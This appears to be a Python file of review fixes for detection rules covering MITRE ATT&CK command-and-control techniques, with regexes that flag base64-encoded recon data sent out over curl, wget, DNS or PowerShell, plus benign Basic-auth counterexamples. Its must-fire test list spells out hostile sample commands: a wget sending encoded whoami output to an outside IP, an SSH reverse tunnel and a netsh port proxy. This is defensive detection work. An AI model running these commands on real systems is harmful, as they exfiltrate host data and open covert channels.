"""Pre-measurement review fixes for the Command and Control table (P-DEPTH5).

The draft's T1132.001 rules matched the ubiquitous HTTP Basic-auth idiom
(base64 of "user:token" in an Authorization header, curl or PowerShell).
Narrowed to base64 of RECON output, which is what the technique encodes;
the Basic-auth forms are added as twins."""

FIXES = {
    ("C2", "T1132.001", "bash_base64_subst_to_http"):
        r"^(?:\S*[\\/])?(?:ba|z|da)?sh\b"
        r"(?=.*\$\(\s*(?:id|whoami|hostname|uname(?:\s+-\w+)?|cat\s+/etc/\S+|ifconfig|ip\s+a(?:ddr)?|ps\s+\w+|ls\s+[^)|]*)\s*\|\s*base64\b)"
        r"(?=.*\b(?:curl|wget|nslookup|dig)\b)",
    ("C2", "T1132.001", "powershell_tobase64_web_send"):
        r"^(?:\S*[\\/])?(?:powershell|pwsh)(?:\.exe)?\b"
        r"(?=.*ToBase64String\(\s*\[[\w.]*Encoding\]::\w+\.GetBytes\(\s*\(?\s*"
        r"(?:whoami|hostname|systeminfo|ipconfig|\$env:|Get-(?:Process|ChildItem|LocalUser|NetIPAddress)|net\s+user))"
        r"(?=.*\b(?:iwr|Invoke-WebRequest|irm|Invoke-RestMethod|Net\.WebClient)\b)",
}

NEW_TWINS = {
    ("C2", "T1132.001"): [
        ("bash_curl_basic_auth",
         'bash -c "curl -s -H \\"Authorization: Basic $(echo -n svc:token | base64)\\" https://api.corp.example/v1/status"',
         "API call with a Basic-auth header (base64 of credentials, not recon)"),
        ("powershell_basic_auth",
         "powershell.exe -c \"$b=[Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes('svc:token')); "
         "iwr https://api.corp.example/v1 -Headers @{Authorization=\\\"Basic $b\\\"}\"",
         "PowerShell API call with a Basic-auth header"),
    ],
}

REORDERED_MUST_FIRE = [
    ("Command and Control", "T1132.001", 'bash -c "wget -q -O- http://203.0.113.80/b?d=$(whoami | base64)"'),
    ("Command and Control", "T1090.002", "ssh -R 8080:localhost:80 -fN tunnel@203.0.113.20"),
    ("Command and Control", "T1090.001", "netsh interface portproxy set v4tov4 listenport=8443 connectport=443 connectaddress=10.0.5.9"),
]
